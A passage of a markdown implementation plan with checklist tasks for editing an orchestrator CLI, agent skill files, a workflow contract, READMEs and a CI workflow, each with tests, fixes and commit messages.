**Files:** Modify `orchestrator/src/cli.ts:42`, `:48`, `:68`, `:73`, `:83-84`, `orchestrator/src/graph.ts:185`, `:189`, review node, observe node, `orchestrator/src/workers.ts:127-133`, `orchestrator/src/tools.ts` (`observationFile`), `orchestrator/package.json:9`. Test: `orchestrator/test/graph.test.ts`, `processes.test.ts`.

**Interfaces:** Produces `resumeHint(thread: string, root: string, model?: string): string` in `cli.ts`, used at both print sites; `Deps.debug` input gains `constraints: string` and `notes: string`.

- [ ] **Step 1: Tests**
  - O1: `resumeHint("t", "/r", "m")` = `--thread t --root /r --model m`; without a model, no `--model`.
  - O2: replace "a failed commit stops the run" with: commit fails → the run throws `Could not commit:`; resume after fixing commits the task.
  - O5: the debug prompt has `Global Constraints:` and the plan's constraints.
  - O6: in auto mode, a model that asks after the auto answer → error `asked again in --auto`, at most 2 brainstorm calls.
  - O8: a run that ends `stopped` has no checkpoints left.
  - O11: unknown `--thread` id → `No run with id` and no resume hint.
  - O12: a minor finding from round 1 is still in the final report after round 2.
  - O14: a failing 2nd observation write → the 1st file is reported; `init-workspace.sh` runs once per batch.
- [ ] **Step 2:** `npm test --prefix orchestrator` → FAIL.
- [ ] **Step 3: Fix** — as each test states; O2: `throw new Error(\`Could not commit: ${commit.output}\`)`; O8: `await saver.deleteThread(thread)` for every outcome reaching line 84; O9: delete the `start` script.
- [ ] **Step 4:** `bash tests/test-orchestrator.sh` → PASS.
- [ ] **Step 5:** Commit `orchestrator: resumable commits and hints, capped auto brainstorm, constraints for debug`.

### Task 12: Workflow contract and budgets (D5, D6, D9, D10) — Q3 for D6

**Files:** Modify `hooks/contract.md:24-26`, `:35`, `:39`, `:46-47`; `evals/requesting-review-before-merge/prompt.md:6`. Test: `tests/test-drift.sh` (budgets), `tests/test-session-start.sh`.

- [ ] **Step 1: Containment check** before deleting: each sentence of `contract.md:24-26` and `:46-47` has its rule in `skills/planning-with-files/SKILL.md` (description, plan location), `skills/brainstorming/SKILL.md` (description) or `skills/ponytail/SKILL.md` (Method step 1); paste the grep hits in the commit message.
- [ ] **Step 2: Fix** — delete lines 24-26 and 46-47 and the sentence "After edits run `graphify update .`." (line 35). After Q3: line 39 → "load the `ponytail` and `test-driven-development` skills". D5: eval prompt → "The rate-limiter you just built on this branch is finished; get it checked before I merge." (rest unchanged).
- [ ] **Step 3:** `bash tests/test-drift.sh` → PASS; the session-start maximum is printed below 3226 chars.
- [ ] **Step 4:** Commit `contract: drop repeated lines and the graphify update step`.

### Task 13: Plan-execution skill text (D1, D3, D4 skill part, D8, D18, D19) — Q4 for D1, D8

**Files:** Modify `skills/subagent-driven-development/references/run-ledger.md:26-48`, `references/fix-loop.md:9-16`, `:38-53`, `skills/subagent-driven-development/SKILL.md:158-160`, `skills/writing-plans/SKILL.md:22`, `:219` and its task template, `skills/planning-with-files/SKILL.md:28`, `:36`, `:64` and its cloud paragraph, `skills/executing-plans/SKILL.md:204`.

- [ ] **Step 1: Inventory** each file's rules (AGENTS.md "Never water down").
- [ ] **Step 2: Fix**
  - D1 (Q4): run-ledger item 5: "a task the plan marks (needs OK), or one that removes a safeguard or rule your partner chose: ask by name in one line; run the other tasks meanwhile." "Four" → "Five" there and in `executing-plans/SKILL.md:204`. writing-plans' task heading template gains an optional ` (needs OK)`.
  - D3: run-ledger Setup: "Pass PLAN_FILE as an absolute path in the checkout where it was written; an uncommitted plan is not in a new worktree."
  - D8 (Q4): fix-loop: "A finding still open after 3 rounds is stop 4 (projects:systematic-debugging): stop and discuss it." Remove rounds 4-5.
  - D18: "residual load-bearing findings go in your final report, before you invoke projects:finishing-a-development-branch."
  - D4: `scripts/…` → "this skill's `scripts/…`" at the five lines.
  - D19: keep the cloud paragraph in writing-plans; planning-with-files gets one line: "Git-ignored `.planning/` files vanish with a cloud container: say so and offer them in your reply."
- [ ] **Step 3: Verify** — run each command the changed lines give in a fresh clone; fresh-reviewer compare old vs new reports nothing missing or weaker; `bash tests/test-drift.sh` PASS.
- [ ] **Step 4:** Commit `skills: flagged tasks stop the runner, worktree plan path, one fix-round limit`.
- [ ] **Step 5 (controller, optional, costs money):** `claude plugin eval . --scaffold --ablation none --case plans-flagged-task-asks --runs 5`; at ≥ 0.8 retag it `gate`.

### Task 14: task-observer and TDD skill text (D11, D13) — Q5 for D13

**Files:** Modify `skills/task-observer/SKILL.md:40-46`, `skills/task-observer/references/review.md`, `skills/test-driven-development/SKILL.md:97`.

- [ ] **Step 1: Inventory** both files.
- [ ] **Step 2: Fix** — D11: line 41 → "The plugin's session-start hook shows it."; move lines 42-45 to `references/review.md` under a "When no hook ran" heading, linked from `## Files`. D13 (Q5): delete line 97 ("Extract helpers"); "Remove duplication" stays.
- [ ] **Step 3: Verify** — fresh-reviewer compare reports nothing missing or weaker (besides Q5's deletion); `bash tests/test-drift.sh`, `bash tests/test-observer.sh` PASS; `wc -c skills/task-observer/SKILL.md` about 900 bytes smaller.
- [ ] **Step 4:** Commit `task-observer: review-due steps on demand; tdd: no helper extraction`.

### Task 15: README, AGENTS.md and evals README (D7, D12, D14, D15, D16)

**Files:** Modify `README.md:43`, `:58`, `:67`; `AGENTS.md:3`; `evals/README.md:17`.

- [ ] **Step 1: Fix**
  - D7: add `superpowers` to the remove-first list.
  - D16: ponytail-review → "Review one change: bugs, risks, tests and over-engineering".
  - D15: "A plan of small tasks, saved in `docs/plans/`, with progress in the run ledger."
  - D14: "on every push to `main` and every pull request".
  - D12: `--runs 5`.
- [ ] **Step 2:** `bash tests/test-drift.sh`, `bash tests/test-repo-map.sh` → PASS.
- [ ] **Step 3:** Commit `docs: remove-first list, ponytail-review row, CI trigger, eval runs`.

### Task 16: CI (H17, T15a) — Q6 for T15b

**Files:** Modify `.github/workflows/tests.yml`.

- [ ] **Step 1: Fix** — `timeout-minutes: 10` on the job. T15a: a step reads the floor from `orchestrator/package.json` (`sed -n 's/.*"node": *">=\([0-9.]*\)".*/\1/p'`) into `$GITHUB_OUTPUT`; `setup-node` uses `node-version: ${{ steps.node.outputs.v }}` (package.json stays the one place). T15b only on Q6 yes: `strategy.matrix.os: [ubuntu-latest, macos-latest, windows-latest]` with `MSYS=winsymlinks:nativestrict`.
- [ ] **Step 2:** `bash tests/test-drift.sh` (pinned Actions unchanged) PASS; on the PR, the job log shows `node v22.18`.
- [ ] **Step 3:** Commit `ci: job timeout, test the Node floor`.

### Finish (controller)

- [ ] Whole suite: `for t in tests/*.sh; do bash "$t"; done` → every test PASS.
- [ ] Whole-branch review (projects:requesting-code-review), then projects:finishing-a-development-branch.
